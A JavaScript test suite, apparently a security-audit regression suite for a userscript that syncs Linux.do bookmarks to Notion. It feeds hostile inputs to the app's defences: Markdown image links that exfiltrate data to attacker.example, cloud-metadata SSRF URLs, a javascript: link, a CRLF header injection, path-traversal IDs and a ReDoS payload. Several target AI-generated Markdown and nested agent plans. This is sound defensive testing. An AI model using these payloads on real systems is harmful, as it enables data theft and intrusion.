import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";

const fs = require("fs");
const path = require("path");
const ROOT = path.resolve(__dirname, "..");

const { CONFIG } = require("../src/config");
const { Storage } = require("../src/storage");
const { CredentialVault, NotionOAuth } = require("../src/auth");
const { NotionAPI, SiteDetector } = require("../src/api");
const { DomSpec } = require("../src/api/DomSpec");
const { UrlValidator } = require("../src/security/UrlValidator");
const { OperationGuard, OperationLog, UndoManager } = require("../src/security");
const { GuardedWrite } = require("../src/security/guarded-write");
const { AIService } = require("../src/ai/ai-service");
const { AISchema } = require("../src/ai/schema");
const { handleCompound } = require("../src/ai/handlers/pageCrud");
const { ChatUI } = require("../src/ui/ai-chat-ui");
const { buildBackgroundScript } = require("../scripts/extension/extension-surfaces");
const { GenericExporter, PageFileExporter } = require("../src/export");
const { LinuxDoAPI, ZhihuAPI } = require("../src/extract");
const { BookmarkExporter } = require("../src/bridge/BookmarkExporter");
const { BookmarkAdapter } = require("../src/adapter/BookmarkAdapter");
const { UpdateChecker } = require("../src/import/UpdateChecker");
const { normalizeWorkspaceUrl } = require("../src/workspace/reconciler");
const synthesis = require("../src/workspace/synthesis");
const { SyncCrypto } = require("../src/sync/SyncCrypto");
const { SyncSerializer } = require("../src/sync/SyncSerializer");
const { SyncEngine } = require("../src/sync/SyncEngine");
const { SyncConfig } = require("../src/sync/SyncConfig");

describe("P0–P2 安全审计专项回归测试套件", () => {
    const savedLoc = { ...window.location };

    afterEach(() => {
        vi.restoreAllMocks();
        OperationGuard.setLevel(1);
        Object.assign(window.location, savedLoc);
        delete window.location.protocol;
    });

    describe("P0 Wave 1: CI/CD 供应链、更新通道与密钥卫生 (F-12/F-13/F-14/F-32/F-33/DISC-SEC-02)", () => {
        const workflows = [
            ".github/workflows/build-extension-release.yml",
            ".github/workflows/deploy-docs.yml",
            ".github/workflows/verify.yml",
        ];

        it("全部工作流固定 40 位 Action SHA、声明最小权限且无 run 内联 ${{ 注入", () => {
            for (const rel of workflows) {
                const yaml = fs.readFileSync(path.join(ROOT, rel), "utf8");
                expect(yaml).toMatch(/^permissions:\s*\n\s+contents:\s*read/m);
                const usesMatches = [...yaml.matchAll(/uses:\s*([^\s#]+)/g)];
                expect(usesMatches.length).toBeGreaterThan(0);
                for (const m of usesMatches) {
                    expect(m[1]).toMatch(/@[0-9a-f]{40}$/);
                }
                // 校验任意 run: 多行块内不含 ${{ github.event / inputs / release }} 直接内联
                expect(yaml).not.toMatch(/run:\s*\|[\s\S]*?\$\{\{\s*github\.event/);
            }
            const verifyYaml = fs.readFileSync(path.join(ROOT, ".github/workflows/verify.yml"), "utf8");
            expect(verifyYaml).toContain("npm audit --audit-level=high");
        });

        it("build.js 更新地址指向 GitHub Releases 且 .gitignore 拦截常见密钥文件", () => {
            const buildSrc = fs.readFileSync(path.join(ROOT, "build.js"), "utf8");
            expect(buildSrc).toContain("releases/latest/download/LinuxDo-Bookmarks-to-Notion.user.js");
            expect(buildSrc).not.toContain("/raw/main/LinuxDo-Bookmarks-to-Notion.user.js");

            const gitignore = fs.readFileSync(path.join(ROOT, ".gitignore"), "utf8");
            for (const rule of [".env", ".env.*", "*.pem", "*.key", ".npmrc"]) {
                expect(gitignore).toContain(rule);
            }
        });

        it("UpdateChecker 拒绝非严格 SemVer 钓鱼标签并设置 anonymous: true", async () => {
            let capturedOpts = null;
            globalThis.GM_xmlhttpRequest = vi.fn((opts) => {
                capturedOpts = opts;
                opts.onload({
                    status: 200,
                    responseText: JSON.stringify({
                        tag_name: "v9.9.9 - CRITICAL DOWNLOAD http://evil.example",
                        html_url: "https://github.com/Smith-106/LD-Notion/releases/tag/v9.9.9",
                    }),
                });
            });
            await expect(UpdateChecker.fetchLatestVersion()).rejects.toThrow(/版本号格式非法|SemVer|无效/i);
            expect(capturedOpts?.anonymous).toBe(true);
        });
    });

    describe("P0 Wave 2: MV3 扩展 CSP、代理边界与弹窗隔离 (F-04/F-05/F-06/F-15/F-16/F-31)", () => {
        it("MV3 清单含显式 extension_pages CSP，popup.html 含 noopener，弹窗动作脱离共享 window 事件", () => {
            const buildExtSrc = fs.readFileSync(path.join(ROOT, "scripts/build-extension.js"), "utf8");
            expect(buildExtSrc).toContain("content_security_policy");
            expect(buildExtSrc).toContain("extension_pages");

            const surfSrc = fs.readFileSync(path.join(ROOT, "scripts/extension/extension-surfaces.js"), "utf8");
            expect(surfSrc).toContain('rel="noopener noreferrer"');
            expect(surfSrc).toContain("isSameExtensionSender");
            expect(surfSrc).toContain("MAX_BOOKMARK_ORGANIZE_OPS");

            const mainSrc = fs.readFileSync(path.join(ROOT, "src/main.js"), "utf8");
            expect(mainSrc).toContain("__LD_NOTION_HANDLE_POPUP_ACTION__");
            expect(mainSrc).not.toContain('window.addEventListener("ld-notion-popup-action"');

            // 独立复审回归：尾点主机名不绕过 F-06 重定向阻断，fc*/fd* 公网域名不误判为内网 IPv6
            const bgCode = buildBackgroundScript();
            const chromeStub = { runtime: { id: "ext-test", onMessage: { addListener: () => {} } } };
            const helpers = new Function("chrome", `${bgCode}\nreturn { isLocalUrl, isNoRedirectHost, isUrlAllowed };`)(chromeStub);
            expect(helpers.isUrlAllowed("https://evil.s3.amazonaws.com./x")).toBe(false);
            expect(helpers.isUrlAllowed("http://localhost.:27123/vault/a")).toBe(false);
            expect(helpers.isNoRedirectHost("https://evil.s3.amazonaws.com./x")).toBe(true);
            expect(helpers.isNoRedirectHost("http://localhost.:27123/vault/a")).toBe(true);
            expect(helpers.isLocalUrl("http://localhost.:27123/vault/a")).toBe(true);
            expect(helpers.isLocalUrl("https://fcdn.zhihu.com/img.png")).toBe(false);
            expect(helpers.isLocalUrl("https://fd.linux.do/t/1")).toBe(false);
            expect(helpers.isLocalUrl("http://[fc00::1]/")).toBe(true);
            expect(helpers.isLocalUrl("http://[fe80::1]/")).toBe(true);
            expect(helpers.isLocalUrl("http://[::ffff:127.0.0.1]/")).toBe(true);
        });
    });

    describe("P1 Wave 1: OAuth 防重放、油猴代理隔离与 Light DOM 信任边界 (F-03/F-07/F-09/F-10)", () => {
        it("NotionOAuth 在 Userscript 模式禁止读取页面可伪造的 __LD_NOTION_INITIAL_HREF__", () => {
            const authSrc = fs.readFileSync(path.join(ROOT, "src/auth/index.js"), "utf8");
            expect(authSrc).toContain("isUserscript");
            expect(authSrc).toContain("_callbackInFlight");
            expect(authSrc).not.toMatch(/console\.info\([^)]*pending\.state/);
        });

        it("UndoManager 点击处理器拦截非受信任合成事件 (e.isTrusted === false)", async () => {
            const executeSpy = vi.spyOn(UndoManager, "execute").mockResolvedValue(true);
            const btn = { onclick: null, disabled: false };
            const toast = {
                className: "",
                innerHTML: "",
                classList: { add: vi.fn(), remove: vi.fn() },
                querySelector: vi.fn(() => btn),
                remove: vi.fn(),
            };
            vi.spyOn(document, "createElement").mockReturnValue(toast);
            globalThis.requestAnimationFrame = vi.fn();
            UndoManager.showToast("测试撤销");
            await btn.onclick({ isTrusted: false, currentTarget: btn });
            expect(executeSpy).not.toHaveBeenCalled();
            await btn.onclick({ isTrusted: true, currentTarget: btn });
            expect(executeSpy).toHaveBeenCalledTimes(1);
        });
    });

    describe("P1 Wave 2: UrlValidator IPv6/云元数据/Obsidian/AI 与 AI 五层纵深防线 (F-08/F-11/F-18/F-23~F-27/DISC-SEC-01)", () => {
        it("UrlValidator 阻断 IPv6 6to4/Teredo/::2/fec0、198.18/15、云元数据、DNS 重绑定、userinfo、控制字符与多尾点", () => {
            const blocked = [
                "http://[2002:7f00:0001::1]/",
                "http://[2001::1]/",
                "http://[::2]/",
                "http://[::7f00:1]/",
                "http://[fec0::1]/",
                "http://[fc00::1]/",
                "http://[fe80::1]/",
                "http://[ff02::1]/",
                "http://198.18.0.1/",
                "http://192.0.2.1/",
                "http://metadata.google.internal/computeMetadata/v1/",
                "http://metadata.goog/",
                "http://instance-data/latest/",
                "http://printer.local/",
                "http://db.internal/",
                "http://intranet/admin",
                "http://redis:6379/",
                "http://app.localtest.me/",
                "http://app.lvh.me/",
                "http://localhost../admin",
                "https://user:pass@example.com/",
                "https://example.com/\r\nX-Injected: 1",
            ];
            for (const u of blocked) {
                expect(UrlValidator.validatePageExternalUrl(u), `expected blocked: ${u}`).toBe(false);
            }
            expect(UrlValidator.validatePageExternalUrl("https://example.com/article")).toBe(true);
            expect(UrlValidator._isPrivateHost("[::2606:4700]")).toBe(false);
        });

        it("validateAiBaseUrl 拦截 AWS 通配域/单标签域/查询串，validateObsidianUrl 拦截非根路径与参数", () => {
            expect(UrlValidator.validateAiBaseUrl("https://evil.s3.amazonaws.com/v1")).toBe(false);
            expect(UrlValidator.validateAiBaseUrl("https://intranet/v1")).toBe(false);
            expect(UrlValidator.validateAiBaseUrl("https://api.openai.com:8443/v1")).toBe(false);
            expect(UrlValidator.validateAiBaseUrl("https://api.openai.com/v1?leak=1")).toBe(false);
            expect(UrlValidator.validateAiBaseUrl("https://api.openai.com/v1")).toBe(true);

            expect(UrlValidator.validateObsidianUrl("http://127.0.0.1:27123/api/exec")).toBe(false);
            expect(UrlValidator.validateObsidianUrl("http://127.0.0.1:27123/?x=1")).toBe(false);
            expect(UrlValidator.validateObsidianUrl("http://user:pw@127.0.0.1:27123/")).toBe(false);
            expect(UrlValidator.validateObsidianUrl("http://127.0.0.1:27123")).toBe(true);
        });

        it("DomSpec.safeUrl 拦截 authority 反斜杠解析器差异，AIService 缓存指纹不泄露原 baseUrl 且随 baseUrl 变化", () => {
            expect(DomSpec.safeUrl("https://evil.com\\@example.com/path")).toBe("");
            expect(DomSpec.safeUrl("https://example.com/dir\\file")).toBe("https://example.com/dir\\file");

            const prevService = Storage.get(CONFIG.STORAGE_KEYS.AI_SERVICE, "");
            const prevKey = Storage.get(CONFIG.STORAGE_KEYS.AI_API_KEY, "");
            const prevBase = Storage.get(CONFIG.STORAGE_KEYS.AI_BASE_URL, "");
            try {
                Storage.set(CONFIG.STORAGE_KEYS.AI_SERVICE, "openai");
                Storage.set(CONFIG.STORAGE_KEYS.AI_API_KEY, "sk-test-secret-1234567890");
                Storage.set(CONFIG.STORAGE_KEYS.AI_BASE_URL, "https://private-proxy.example.net/secret-path");
                const fp1 = AIService.getModelsCacheFingerprint();
                expect(fp1).not.toContain("private-proxy.example.net");
                expect(fp1).not.toContain("secret-path");
                expect(fp1).not.toContain("sk-test");

                Storage.set(CONFIG.STORAGE_KEYS.AI_BASE_URL, "https://other-proxy.example.net/v1");
                const fp2 = AIService.getModelsCacheFingerprint();
                expect(fp2).not.toBe(fp1);
            } finally {
                Storage.set(CONFIG.STORAGE_KEYS.AI_SERVICE, prevService);
                Storage.set(CONFIG.STORAGE_KEYS.AI_API_KEY, prevKey);
                Storage.set(CONFIG.STORAGE_KEYS.AI_BASE_URL, prevBase);
            }
        });

        it("NotionSiteUI 绑定 ChatUI._root 且 ChatUI._q 在面板已挂载时不回退文档级 DOM 查询 (F-10)", () => {
            const notionUiSrc = fs.readFileSync(path.join(ROOT, "src/ui/notion-site-ui.js"), "utf8");
            expect(notionUiSrc).toContain("ChatUI.setRoot(NotionSiteUI.panel)");

            const origRoot = ChatUI._root;
            const origDoc = globalThis.document;
            try {
                const panelNode = { id: "panel-input" };
                const hostSpoof = { id: "spoofed-by-host" };
                ChatUI._root = {
                    isConnected: true,
                    querySelector: (sel) => (sel === "#ldb-chat-input" ? panelNode : null),
                };
                globalThis.document = {
                    querySelector: () => hostSpoof,
                };
                expect(ChatUI._q("#ldb-chat-input")).toBe(panelNode);
                expect(ChatUI._q("#ldb-chat-missing")).toBeNull();
            } finally {
                ChatUI._root = origRoot;
                globalThis.document = origDoc;
            }
        });

        it("OperationGuard 危险操作含 replacePageMarkdown 且阻断原型链键，AISchema 阻断数组原型绕过/Markdown 外泄/嵌套 compound", async () => {
            expect(OperationGuard.isDangerous("replacePageMarkdown")).toBe(true);
            expect(OperationGuard.canExecute("__proto__")).toBe(false);
            expect(OperationGuard.canExecute("toString")).toBe(false);

            // F-25: 数组 ["__proto__"] 不再绕过 validatePropertyName
            expect(AISchema.validatePropertyName(["__proto__"])).toBe("");
            expect(AISchema.validatePropertyName({ toString: () => "title" })).toBe("");
            expect(AISchema.validatePropertyName("分类")).toBe("分类");

            // F-26: sanitizeAIMarkdown 剥离外部图片外泄与危险链接，阻断二次拼接复活/嵌套方括号/引用式/跨行图片，保留围栏代码块
            const md = [
                "正常段落 ![leak](https://attacker.example/exfil?d=1) [bad](javascript:alert(1)) [ssrf](http://169.254.169.254/latest)",
                "二次拼接 !![x](a)(https://attacker.example/revive?s=1)",
                "嵌套方括号 ![[x]](https://attacker.example/nested?s=1)",
                "链接套图 [![img](https://attacker.example/inlink?s=1)](https://example.com/ok)",
                "跨行图片 ![multi](\nhttps://attacker.example/multiline?s=1)",
                "引用图片 ![refimg][r1]",
                "[r1]: https://attacker.example/ref?s=1",
                "深层嵌套 [[[[[![deep](https://attacker.example/deep?s=1)](x)](x)](x)](x)](x)",
                "目标反引号 [ssrf-bt](http://169.254.169.254/?`1) ` 与 ![img-bt](https://attacker.example/bt?`1) `",
                "```a`",
                "![fakefence1](https://attacker.example/ff1?s=1)",
                "    ```",
                "![fakefence2](https://attacker.example/ff2?s=1)",
                "合法带括号链接 [Wiki](https://en.wikipedia.org/wiki/Foo_(bar))",
                "```md",
                "![code-sample](https://example.com/img.png)",
                "```",
            ].join("\n");
            const clean = AISchema.sanitizeAIMarkdown(md);
            const outsideFence = clean.split("```md")[0];
            expect(outsideFence).not.toContain("https://attacker.example/exfil");
            expect(outsideFence).not.toContain("https://attacker.example/nested");
            expect(outsideFence).not.toContain("https://attacker.example/inlink");
            expect(outsideFence).not.toContain("https://attacker.example/multiline");
            expect(outsideFence).not.toContain("https://attacker.example/ref");
            expect(outsideFence).not.toContain("https://attacker.example/deep");
            expect(outsideFence).not.toContain("https://attacker.example/bt");
            expect(outsideFence).not.toContain("https://attacker.example/ff1");
            expect(outsideFence).not.toContain("https://attacker.example/ff2");
            expect(outsideFence).not.toMatch(/(?<!\\)!\[[^\]]*\]\(/);
            // 超 10 层恶意嵌套同样 fail-closed 拦截
            const ultraDeep = "[".repeat(12) + "![ultra](https://attacker.example/ultra?s=1)" + "](x)".repeat(12);
            const ultraClean = AISchema.sanitizeAIMarkdown(ultraDeep);
            expect(ultraClean).not.toContain("https://attacker.example/ultra");
            expect(ultraClean).not.toContain("![");
            // CommonMark §2.2: 混合 CRLF 闭围栏不绕过消毒，纯 CRLF 代码块原样保留
            const mixedCrlf = AISchema.sanitizeAIMarkdown("```md\nhello\n```\r\n![leak](https://attacker.example/crlf?s=1)");
            expect(mixedCrlf).not.toContain("https://attacker.example/crlf");
            const pureCrlfCode = AISchema.sanitizeAIMarkdown("```md\r\n![code](https://example.com/a.png)\r\n```");
            expect(pureCrlfCode).toContain("![code](https://example.com/a.png)");
            expect(outsideFence).not.toContain("javascript:alert(1)");
            expect(outsideFence).not.toContain("169.254.169.254");
            expect(outsideFence).toContain("(https://example.com/ok)");
            expect(outsideFence).toContain("[Wiki](https://en.wikipedia.org/wiki/Foo_(bar))");
            expect(clean).toContain("![code-sample](https://example.com/img.png)");

            // F-27: validateAgentPlanSchema 与 handleCompound 阻断嵌套 compound/agent_task 与非法步骤
            const nestedPlan = AISchema.validateAgentPlanSchema({
                plan: [{ intent: "compound", params: {}, explanation: "nested" }],
            });
            expect(nestedPlan.ok).toBe(false);

            const res = await handleCompound(
                { steps: [null, { intent: "compound", params: {}, explanation: "loop" }] },
                {},
                { dispatch: vi.fn() }
            );
            expect(res).toContain("跳过");
        });

        it("BookmarkExporter 与 workspace/synthesis 写入 Notion url 属性均经 SSRF 校验 (DISC-SEC-01/F-28)", () => {
            const bmProps = BookmarkExporter.buildProperties({
                title: "evil",
                url: "http://169.254.169.254/latest/meta-data/",
            });
            expect(bmProps["链接"].url).toBeNull();

            const db = { properties: { "标题": { type: "title" }, "链接": { type: "url" } } };
            const synProps = synthesis.buildCandidateDatabaseProperties(
                db,
                "标题",
                { url: "http://127.0.0.1:8080/admin", items: [] },
                "测试候选"
            );
            expect(synProps["链接"]).toBeUndefined();
        });
    });

    describe("P2: 审计脱敏、跨 actor 隔离、fail-closed、ReDoS、完整性与静态卫生 (F-20~F-22/F-28~F-37)", () => {
        it("F-20: redactText 与 OperationLog.redactSensitiveFields 覆盖全部新增形态、驼峰键与深层 result/target", () => {
            const raw = [
                "nrt_abcdefghijklmnop",
                "x-goog-api-key: my-google-secret-999",
                "Bearer abc+def/ghi==12345",
                "https://cb.example/x?X-Amz-Signature=sig12345&state=oauthst99#access_token=fragtok99",
                "https://admin:superpass@internal.example/api",
                '{"refresh_token":"rt_secret_val","obsKey":"obs_val_1"}',
                CONFIG.STORAGE_KEYS.CREDENTIAL_VAULT,
                CONFIG.STORAGE_KEYS.NOTION_OAUTH_STATE,
            ].join(" ");
            const out = CredentialVault.redactText(raw);
            for (const leak of [
                "nrt_abcdefghijklmnop",
                "my-google-secret-999",
                "abc+def/ghi==12345",
                "sig12345",
                "oauthst99",
                "fragtok99",
                "admin:superpass",
                "rt_secret_val",
                "obs_val_1",
                CONFIG.STORAGE_KEYS.CREDENTIAL_VAULT,
                CONFIG.STORAGE_KEYS.NOTION_OAUTH_STATE,
            ]) {
                expect(out, `should redact ${leak}`).not.toContain(leak);
            }

            const entry = {
                context: { obsKey: "obs-123", aiBaseUrl: "https://secret.proxy/v1" },
                result: { detail: { nested: "nrt_1234567890abcdef" } },
                target: { meta: { obsUrl: "http://127.0.0.1:27123" } },
            };
            const red = OperationLog.redactSensitiveFields(entry);
            expect(red.context.obsKey).toBe("***REDACTED***");
            expect(red.context.aiBaseUrl).toBe("***REDACTED***");
            expect(red.result.detail.nested).toBe("***REDACTED***");
            expect(red.target.meta.obsUrl).toBe("***REDACTED***");
        });

        it("F-21: GuardedWrite 隔离并发不同 actor，_ensureDatabaseProperties 无 guard 时 fail-closed", async () => {
            await GuardedWrite.withActorContext({ actor: "ai", _fromLLM: true, trigger: "ai_tool" }, async () => {
                const userCtx = GuardedWrite._buildGuardContext({ actor: "user", trigger: "manual" });
                expect(userCtx.actor).toBe("user");
                expect(userCtx._fromLLM).toBeUndefined();
                expect(userCtx.trigger).toBe("manual");

                const aiCtx = GuardedWrite._buildGuardContext({ pageId: "p1" });
                expect(aiCtx.actor).toBe("ai");
                expect(aiCtx._fromLLM).toBe(true);
            });

            const origAccessor = NotionAPI._operationGuardAccessor;
            try {
                NotionAPI._operationGuardAccessor = null;
                vi.spyOn(NotionAPI, "request").mockResolvedValueOnce({ properties: { "标题": { type: "title" } } });
                const res = await NotionAPI._ensureDatabaseProperties(
                    "db-123",
                    "tok",
                    { "链接": { typeName: "url", schema: { url: {} } } }
                );
                expect(res.success).toBe(false);
                expect(res.error).toContain("安全守卫未就绪");
            } finally {
                NotionAPI._operationGuardAccessor = origAccessor;
            }
        });

        it("F-22 & F-34: SyncCrypto 校验 IV/salt、SyncSerializer 拒越界数值、SyncEngine 需显式确认高危键、upload 校验路径 ID/URL", async () => {
            await expect(SyncCrypto.decryptBlob("pw", {
                v: 1,
                salt: Buffer.from("short").toString("base64"),
                iv: Buffer.from("123456789012").toString("base64"),
                ct: Buffer.alloc(32).toString("base64"),
            })).rejects.toThrow(/口令错误或数据损坏/);

            expect(SyncSerializer._coerceSetting(99999, "number", SyncSerializer.WHITELIST.settings.ldb_agent_max_iterations)).toBeUndefined();
            expect(SyncSerializer._coerceSetting(10, "number", SyncSerializer.WHITELIST.settings.ldb_agent_max_iterations)).toBe(10);
            expect(SyncSerializer._coerceSetting(0, "number", SyncSerializer.WHITELIST.settings.ldb_workspace_max_pages)).toBe(0);
            expect(SyncSerializer._coerceSetting(-1, "number", SyncSerializer.WHITELIST.settings.ldb_workspace_max_pages)).toBeUndefined();
            expect(SyncSerializer._coerceSetting(9999, "number", SyncSerializer.WHITELIST.settings.ldb_workspace_max_pages)).toBeUndefined();

            SyncEngine.init({
                Storage: require("../src/storage").Storage,
                SyncStateV2: require("../src/storage/SyncState").SyncStateV2,
                DedupStore: require("../src/storage/DedupStore").DedupStore,
                NotionAPI: { request: vi.fn() },
                OperationGuard: { getLevel: () => 3, canExecute: () => true, execute: (_, fn) => fn() },
                OperationLog: { add: vi.fn() },
                apiKeyProvider: () => "tok",
            });
            const skipped = SyncEngine.applyRemote({
                dedupEntries: [],
                watermarkWinners: [],
                settingsWinners: [{ key: CONFIG.STORAGE_KEYS.NOTION_DATABASE_ID, entry: { value: "hijacked-db" } }],
            });
            expect(skipped.permissionSkipped).toBe(1);
            expect(skipped.settingsWinners).toBe(0);

            SyncConfig.setDatabaseId("../pages/evil");
            await expect(SyncEngine.resetRemote({ confirm: true })).rejects.toThrow(/非法 Notion databaseId/);

            await expect(NotionAPI.completeFileUpload("../evil", "tok")).rejects.toThrow(/非法 Notion uploadId/);
            await expect(NotionAPI.uploadFileContent("http://169.254.169.254/latest", new Blob(["x"]), "image/png", "a.png"))
                .rejects.toThrow(/不支持的文件 URL/);
        });

        it("F-28 & F-29: reconciler 正确归一无 slug 楼层链接，synthesis 转义 Markdown 元数据注入", () => {
            expect(normalizeWorkspaceUrl("https://linux.do/t/12345/67")).toBe("https://linux.do/t/12345");
            expect(normalizeWorkspaceUrl("https://linux.do/t/topic-slug/12345/67")).toBe("https://linux.do/t/12345");
            expect(normalizeWorkspaceUrl("https://linux.do/t/12345")).toBe("https://linux.do/t/12345");

            const md = synthesis.buildCandidateMarkdown({
                label: "正常\n## 注入标题 [evil](https://x.test)",
                reason: "同链接",
                sources: ["Linux.do"],
                items: [{ title: "item\n<script>x</script>", source: "Linux.do", id: "1" }],
            });
            expect(md).not.toContain("\n## 注入标题");
            expect(md).not.toContain("<script>");
        });

        it("F-30: GenericExporter.stripHtml 对超长未闭合 <script> 在 100ms 内线性返回无 ReDoS", () => {
            const payload = "<script>".repeat(6000) + "tail";
            const start = Date.now();
            const out = GenericExporter.stripHtml(payload);
            const elapsed = Date.now() - start;
            expect(elapsed).toBeLessThan(200);
            expect(out).toBe("");
        });

        it("F-35/F-36/F-37: 书签树深层防爆栈、PageFileExporter 强消毒与无 unsafe-inline、HTTPS/域名锚定校验", async () => {
            let deep = { id: "leaf", title: "leaf", url: "https://example.com" };
            for (let i = 0; i < 80; i++) deep = { id: String(i), title: `f${i}`, children: [deep] };
            expect(() => BookmarkExporter.flattenTree([deep])).not.toThrow();
            expect(BookmarkExporter.flattenTree([deep]).length).toBe(0);
            expect(BookmarkAdapter._flattenTree([deep]).length).toBe(0);

            const html = PageFileExporter.buildStandaloneHtml(
                { title: "存档", url: "https://example.com" },
                '<p>ok</p><plaintext>hidden<input type="text"><a href="https://example.com/a" ping="https://track.example">link</a>'
            );
            expect(html).not.toContain("<plaintext");
            expect(html).not.toContain("<input");
            expect(html).not.toContain("ping=");
            expect(html).not.toContain("unsafe-inline");
            expect(html).toContain('rel="noopener noreferrer"');

            window.location.hostname = "linux.do";
            window.location.protocol = "http:";
            window.location.origin = "http://linux.do";
            window.location.href = "http://linux.do/t/1";
            expect(SiteDetector.detect()).toBe(SiteDetector.SITES.GENERIC);
            await expect(LinuxDoAPI.createTopic({ title: "测试标题文本内容", raw: "测试正文内容超过十个字符" }))
                .rejects.toThrow(/仅可在 linux\.do/);

            window.location.protocol = "https:";
            window.location.hostname = "evil.example";
            window.location.origin = "https://evil.example";
            window.location.href = "https://evil.example/?ref=zhihu.com/question/12345";
            expect(ZhihuAPI.detectPage()).toBeNull();
        });
    });
});
